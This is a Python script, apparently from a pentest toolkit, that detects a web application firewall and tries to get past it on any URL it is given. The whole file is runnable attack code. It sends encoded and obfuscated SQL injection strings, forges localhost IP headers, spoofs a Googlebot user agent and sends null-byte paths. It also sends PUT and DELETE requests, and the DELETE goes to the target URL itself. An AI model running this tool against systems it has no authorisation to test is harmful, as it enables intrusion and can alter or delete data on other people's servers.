#!/usr/bin/env python3
"""
WAF/Firewall Evasion Techniques
Tests various bypasses and obfuscation methods
"""

import requests
import time
import json
from urllib.parse import quote, quote_plus, urljoin
import random
import string

class WAFEvasion:
    """WAF and Firewall evasion techniques"""

    def __init__(self, url, output_dir):
        self.url = url
        self.output_dir = output_dir
        self.session = requests.Session()
        self.session.timeout = 5  # OPTIMIZED: 5s default timeout
        self.vulnerabilities = []
        self.waf_detected = False
        self.waf_name = "Unknown"
        
        # OPTIMIZED: Configure session for speed
        self.session.max_redirects = 3
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=10,
            pool_maxsize=20,
            max_retries=1  # Fast fail
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        # User agents for rotation
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15',
            'Googlebot/2.1 (+http://www.google.com/bot.html)',
            'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)',
        ]

    def scan(self):
        """Main WAF evasion scanning function"""
        print(f"[*] Starting WAF/Firewall evasion tests for {self.url}")

        try:
            # Detect WAF first
            self.detect_waf()

            # Test evasion techniques
            self.test_user_agent_evasion()
            self.test_header_manipulation()
            self.test_encoding_bypasses()
            self.test_case_manipulation()
            self.test_parameter_pollution()
            self.test_http_verb_tampering()
            self.test_chunked_encoding()
            self.test_ip_spoofing()
            self.test_null_byte_injection()
            self.test_unicode_normalization()

            # Generate report
            self.generate_report()

        except Exception as e:
            print(f"[!] Error in WAF evasion testing: {e}")

        return self.vulnerabilities

    def detect_waf(self):
        """Detect if WAF is present"""
        print("[*] Detecting WAF/Firewall...")

        try:
            # Test with malicious payload - OPTIMIZED: 3s timeout
            test_payload = "' OR '1'='1"
            test_url = f"{self.url}?test={test_payload}"

            response = self.session.get(test_url, timeout=3, verify=False)

            # WAF signatures
            waf_signatures = {
                'Cloudflare': ['cf-ray', 'cloudflare', '__cfduid'],
                'AWS WAF': ['x-amzn-requestid', 'x-amz-'],
                'Akamai': ['akamai', 'x-akamai'],
                'Sucuri': ['sucuri', 'x-sucuri'],
                'Imperva': ['incapsula', 'x-cdn', '_incap_'],
                'ModSecurity': ['mod_security', 'NOYB'],
                'F5 BIG-IP': ['BigIP', 'F5-TrafficShield', 'X-WA-Info', 'MRHSession'],  # More specific signatures
                'Barracuda': ['barracuda', 'barra_counter'],
                'Fortinet FortiWeb': ['fortigate', 'fortiweb'],
                'Wordfence': ['wordfence', 'wfwaf'],
            }

            # Check headers and content
            headers = str(response.headers).lower()
            content = response.text.lower()

            for waf_name, signatures in waf_signatures.items():
                if any(sig.lower() in headers or sig.lower() in content for sig in signatures):
                    self.waf_detected = True
                    self.waf_name = waf_name
                    print(f"[+] WAF detected: {waf_name}")

                    self.vulnerabilities.append({
                        'type': 'WAF Detected',
                        'severity': 'INFO',
                        'description': f'Web Application Firewall detected: {waf_name}',
                        'recommendation': 'Use evasion techniques to bypass WAF'
                    })
                    return

            # Check for blocked response
            if response.status_code in [403, 406, 419, 429, 503]:
                self.waf_detected = True
                self.waf_name = "Generic WAF"
                print(f"[+] WAF detected: Generic (status code {response.status_code})")

                self.vulnerabilities.append({
                    'type': 'WAF Detected',
                    'severity': 'INFO',
                    'description': f'Possible WAF detected (HTTP {response.status_code} on malicious payload)',
                    'recommendation': 'Test evasion techniques'
                })

        except Exception as e:
            print(f"[!] Error detecting WAF: {e}")

    def test_user_agent_evasion(self):
        """Test user agent rotation bypass"""
        print("[*] Testing User-Agent evasion...")

        try:
            # Test with normal UA - OPTIMIZED: 3s timeout
            normal_response = self.session.get(self.url, timeout=3, verify=False)
            normal_status = normal_response.status_code

            # Test with Googlebot UA (often whitelisted)
            googlebot_headers = {
                'User-Agent': 'Googlebot/2.1 (+http://www.google.com/bot.html)'
            }
            googlebot_response = self.session.get(self.url, headers=googlebot_headers, timeout=3, verify=False)

            if googlebot_response.status_code == 200 and normal_status in [403, 503]:
                print(f"[+] User-Agent bypass successful!")

                self.vulnerabilities.append({
                    'type': 'WAF Bypass - User Agent',
                    'severity': 'MEDIUM',
                    'description': 'WAF can be bypassed using Googlebot User-Agent',
                    'recommendation': 'Do not whitelist based on User-Agent alone',
                    'verification': f"curl -H 'User-Agent: Googlebot/2.1' {self.url}"
                })

        except Exception as e:
            print(f"[!] Error testing User-Agent evasion: {e}")

    def test_header_manipulation(self):
        """Test header-based bypasses"""
        print("[*] Testing header manipulation...")

        bypass_headers = [
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Originating-IP': '127.0.0.1'},
            {'X-Remote-IP': '127.0.0.1'},
            {'X-Remote-Addr': '127.0.0.1'},
            {'X-Client-IP': '127.0.0.1'},
            {'X-Real-IP': '127.0.0.1'},
            {'X-Forwarded-Host': 'localhost'},
            {'Forwarded': 'for=127.0.0.1'},
        ]

        try:
            for header in bypass_headers:
                response = self.session.get(self.url, headers=header, timeout=2, verify=False)  # OPTIMIZED: 2s

                if response.status_code == 200:
                    header_name = list(header.keys())[0]
                    print(f"[+] Header bypass may work: {header_name}")

        except Exception as e:
            print(f"[!] Error testing header manipulation: {e}")

    def test_encoding_bypasses(self):
        """Test various encoding bypasses"""
        print("[*] Testing encoding bypasses...")

        test_payloads = {
            'URL Encoded': quote("' OR '1'='1"),
            'Double URL Encoded': quote(quote("' OR '1'='1")),
            'Unicode': "\\u0027 OR \\u0031=\\u0031",
            'Hex': "0x27 OR 0x31=0x31",
            'Base64': "JyBPUiAnMSc9JzE=",  # ' OR '1'='1 in base64
        }

        try:
            for encoding_type, payload in test_payloads.items():
                test_url = f"{self.url}?test={payload}"
                response = self.session.get(test_url, timeout=2, verify=False)  # OPTIMIZED: 2s

                # Check if payload was executed (not blocked)
                if response.status_code == 200 and 'error' not in response.text.lower():
                    print(f"[+] {encoding_type} bypass may work")

        except Exception as e:
            print(f"[!] Error testing encoding bypasses: {e}")

    def test_case_manipulation(self):
        """Test case variation bypasses"""
        print("[*] Testing case manipulation...")

        test_cases = [
            "' OR '1'='1",           # Normal
            "' oR '1'='1",           # Mixed case
            "' Or '1'='1",           # Mixed case 2
            "' %6Fr '1'='1",         # Hex encoded 'o'
            "' /*!OR*/ '1'='1",      # MySQL comment
        ]

        try:
            for payload in test_cases:
                test_url = f"{self.url}?test={payload}"
                response = self.session.get(test_url, timeout=5, verify=False)

                if response.status_code == 200:
                    print(f"[+] Case variation may bypass: {payload}")

        except Exception as e:
            print(f"[!] Error testing case manipulation: {e}")

    def test_parameter_pollution(self):
        """Test HTTP Parameter Pollution"""
        print("[*] Testing HTTP Parameter Pollution...")

        try:
            # Test multiple times to account for dynamic content
            baseline_sizes = []
            for _ in range(3):
                normal_response = self.session.get(self.url, timeout=5, verify=False)
                baseline_sizes.append(len(normal_response.text))
                time.sleep(0.5)

            baseline_avg = sum(baseline_sizes) / len(baseline_sizes)
            baseline_variance = max(baseline_sizes) - min(baseline_sizes)

            # Test duplicate parameters multiple times
            polluted_sizes = []
            polluted_url = f"{self.url}?id=1&id=2&id=3"
            for _ in range(3):
                polluted_response = self.session.get(polluted_url, timeout=5, verify=False)
                polluted_sizes.append(len(polluted_response.text))
                time.sleep(0.5)

            polluted_avg = sum(polluted_sizes) / len(polluted_sizes)

            # Calculate if there's a significant difference beyond normal variance
            difference = abs(polluted_avg - baseline_avg)
            threshold = baseline_variance + 100  # Allow 100 chars of normal variation

            # Only report if:
            # 1. Difference is SIGNIFICANT (beyond normal page variance)
            # 2. Not just random dynamic content changes
            # 3. Consistently different across multiple requests
            if (polluted_response.status_code == 200 and
                difference > threshold and
                difference > 500 and  # At least 500 chars difference
                'error' not in polluted_response.text.lower()[:500]):

                print(f"[+] Parameter pollution may be possible")
                print(f"    Baseline avg: {baseline_avg:.0f} chars, Polluted avg: {polluted_avg:.0f} chars")
                print(f"    Difference: {difference:.0f} chars (threshold: {threshold:.0f})")

                self.vulnerabilities.append({
                    'type': 'HTTP Parameter Pollution',
                    'severity': 'MEDIUM',
                    'description': f'Application processes duplicate parameters differently (content difference: {difference:.0f} chars)',
                    'recommendation': 'Properly handle duplicate parameters',
                    'verification': f"curl '{polluted_url}'"
                })
            else:
                print(f"[-] Parameter pollution not detected")
                print(f"    Baseline: {baseline_avg:.0f} chars, Polluted: {polluted_avg:.0f} chars, Diff: {difference:.0f}")

        except Exception as e:
            print(f"[!] Error testing parameter pollution: {e}")

    def test_http_verb_tampering(self):
        """Test HTTP verb tampering"""
        print("[*] Testing HTTP verb tampering...")

        dangerous_methods = {
            'PUT': self._test_put_method,
            'DELETE': self._test_delete_method,
            'TRACE': self._test_trace_method,
            'PATCH': self._test_patch_method,
        }

        try:
            # First check OPTIONS to see what methods are advertised
            allowed_methods = self._check_options_method()

            # Test dangerous methods
            for method, test_func in dangerous_methods.items():
                is_vulnerable, evidence = test_func()

                if is_vulnerable:
                    print(f"[+] {method} method is REALLY enabled and functional")

                    self.vulnerabilities.append({
                        'type': 'Dangerous HTTP Method Enabled',
                        'severity': 'HIGH' if method in ['PUT', 'DELETE'] else 'MEDIUM',
                        'description': f'{method} method is enabled and functional. {evidence}',
                        'recommendation': f'Disable {method} method if not needed',
                        'verification': f"curl -X {method} {self.url}"
                    })
                else:
                    print(f"[-] {method} method is disabled or non-functional")

        except Exception as e:
            print(f"[!] Error testing HTTP verb tampering: {e}")

    def _check_options_method(self):
        """Check OPTIONS method for allowed methods"""
        try:
            response = requests.options(self.url, timeout=5, verify=False, allow_redirects=False)
            allow_header = response.headers.get('Allow', '')
            if allow_header:
                print(f"[*] Server advertises: {allow_header}")
                return allow_header.split(',')
            return []
        except:
            return []

    def _test_put_method(self):
        """Test if PUT method actually works"""
        try:
            # Try to PUT data without following redirects
            test_data = "TEST_DATA_" + ''.join(random.choices(string.ascii_letters, k=8))
            test_path = f"{self.url.rstrip('/')}/test_{random.randint(1000,9999)}.txt"

            response = requests.put(
                test_path,
                data=test_data,
                timeout=5,
                verify=False,
                allow_redirects=False  # Don't follow redirects!
            )

            # PUT is truly enabled if we get 200, 201, or 204 (not 301/302)
            if response.status_code in [200, 201, 204]:
                return True, f"Server accepts PUT requests (HTTP {response.status_code})"

            return False, None

        except Exception as e:
            return False, None

    def _test_delete_method(self):
        """Test if DELETE method actually works"""
        try:
            # Try DELETE without following redirects
            response = requests.delete(
                self.url,
                timeout=5,
                verify=False,
                allow_redirects=False  # Don't follow redirects!
            )

            # DELETE is truly enabled if we get 200, 202, 204 (not 301/302/405)
            if response.status_code in [200, 202, 204]:
                return True, f"Server accepts DELETE requests (HTTP {response.status_code})"

            return False, None

        except Exception as e:
            return False, None

    def _test_trace_method(self):
        """Test if TRACE method works (XST vulnerability)"""
        try:
            # TRACE should echo back the request
            custom_header = f"X-Test-{random.randint(1000,9999)}"
            headers = {custom_header: "TraceTest"}

            response = requests.request(
                'TRACE',
                self.url,
                headers=headers,
                timeout=5,
                verify=False,
                allow_redirects=False
            )

            # TRACE is enabled if:
            # 1. We get 200 OK
            # 2. Response body contains our custom header (echo)
            if response.status_code == 200 and custom_header in response.text:
                return True, "TRACE method echoes request (Cross-Site Tracing vulnerability)"

            return False, None

        except Exception as e:
            return False, None

    def _test_patch_method(self):
        """Test if PATCH method works"""
        try:
            response = requests.patch(
                self.url,
                data='{"test": "data"}',
                timeout=5,
                verify=False,
                allow_redirects=False
            )

            if response.status_code in [200, 202, 204]:
                return True, f"Server accepts PATCH requests (HTTP {response.status_code})"

            return False, None

        except Exception as e:
            return False, None

    def test_chunked_encoding(self):
        """Test chunked transfer encoding bypass"""
        print("[*] Testing chunked encoding...")

        try:
            headers = {
                'Transfer-Encoding': 'chunked'
            }
            response = self.session.get(self.url, headers=headers, timeout=5, verify=False)

            if response.status_code == 200:
                print(f"[+] Chunked encoding accepted")

        except Exception as e:
            print(f"[!] Error testing chunked encoding: {e}")

    def test_ip_spoofing(self):
        """Test IP spoofing via headers"""
        print("[*] Testing IP spoofing...")

        try:
            # Get baseline response without spoofed headers
            normal_response = self.session.get(self.url, timeout=5, verify=False)
            normal_content = normal_response.text
            normal_status = normal_response.status_code

            # Test with localhost spoofing (common bypass for admin panels)
            localhost_headers = {
                'X-Forwarded-For': '127.0.0.1',
                'X-Real-IP': '127.0.0.1',
                'X-Originating-IP': '127.0.0.1',
                'Client-IP': '127.0.0.1',
            }

            spoofed_response = self.session.get(self.url, headers=localhost_headers, timeout=5, verify=False)

            # Check if spoofing changes behavior:
            # 1. Different status code (e.g., 200 vs 403 - access granted!)
            # 2. Significantly different content (different page shown)
            # 3. New content appears (admin panel, hidden features)

            content_difference = abs(len(spoofed_response.text) - len(normal_content))
            content_changed_significantly = content_difference > 100  # More than 100 chars difference

            if (spoofed_response.status_code != normal_status or
                content_changed_significantly):

                print(f"[+] IP spoofing affects server behavior! " +
                      f"(Status: {normal_status} -> {spoofed_response.status_code}, " +
                      f"Content diff: {content_difference} chars)")

                self.vulnerabilities.append({
                    'type': 'IP Spoofing Possible',
                    'severity': 'HIGH' if spoofed_response.status_code == 200 and normal_status == 403 else 'MEDIUM',
                    'description': (
                        f'Application trusts spoofed IP headers. '
                        f'Normal request: HTTP {normal_status}, '
                        f'Spoofed request: HTTP {spoofed_response.status_code}. '
                        f'This could allow bypassing IP-based access controls.'
                    ),
                    'recommendation': 'Validate client IP from trusted sources only (REMOTE_ADDR, not headers)'
                })
            else:
                print(f"[-] IP spoofing has no effect (server properly validates IP)")

        except Exception as e:
            print(f"[!] Error testing IP spoofing: {e}")

    def test_null_byte_injection(self):
        """Test null byte injection"""
        print("[*] Testing null byte injection...")

        payloads = [
            "test%00.php",
            "test\x00.php",
            "test%00",
        ]

        try:
            for payload in payloads:
                test_url = f"{self.url}/{payload}"
                response = self.session.get(test_url, timeout=5, verify=False)

                if response.status_code == 200:
                    print(f"[+] Null byte injection may work: {payload}")

        except Exception as e:
            print(f"[!] Error testing null byte injection: {e}")

    def test_unicode_normalization(self):
        """Test unicode normalization bypass"""
        print("[*] Testing unicode normalization...")

        # Unicode variations of single quote
        unicode_payloads = [
            "\u0027 OR 1=1",      # Standard single quote
            "\u02B9 OR 1=1",      # Modifier letter prime
            "\u02BC OR 1=1",      # Modifier letter apostrophe
            "\u02C8 OR 1=1",      # Modifier letter vertical line
        ]

        try:
            for payload in unicode_payloads:
                test_url = f"{self.url}?test={payload}"
                response = self.session.get(test_url, timeout=5, verify=False)

                if response.status_code == 200:
                    print(f"[+] Unicode variation may bypass")

        except Exception as e:
            print(f"[!] Error testing unicode normalization: {e}")

    def generate_report(self):
        """Generate WAF evasion report"""
        report_file = f"{self.output_dir}/waf_evasion.json"

        report = {
            'url': self.url,
            'waf_detected': self.waf_detected,
            'waf_name': self.waf_name,
            'vulnerabilities': self.vulnerabilities
        }

        try:
            with open(report_file, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"[+] WAF evasion report saved: {report_file}")
        except Exception as e:
            print(f"[!] Error saving report: {e}")

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage: python3 waf_evasion.py <url> [output_dir]")
        sys.exit(1)

    url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else '.'

    if not url.startswith('http'):
        url = f'https://{url}'

    scanner = WAFEvasion(url, output_dir)
    vulnerabilities = scanner.scan()

    print(f"\n[*] Found {len(vulnerabilities)} WAF/evasion findings")
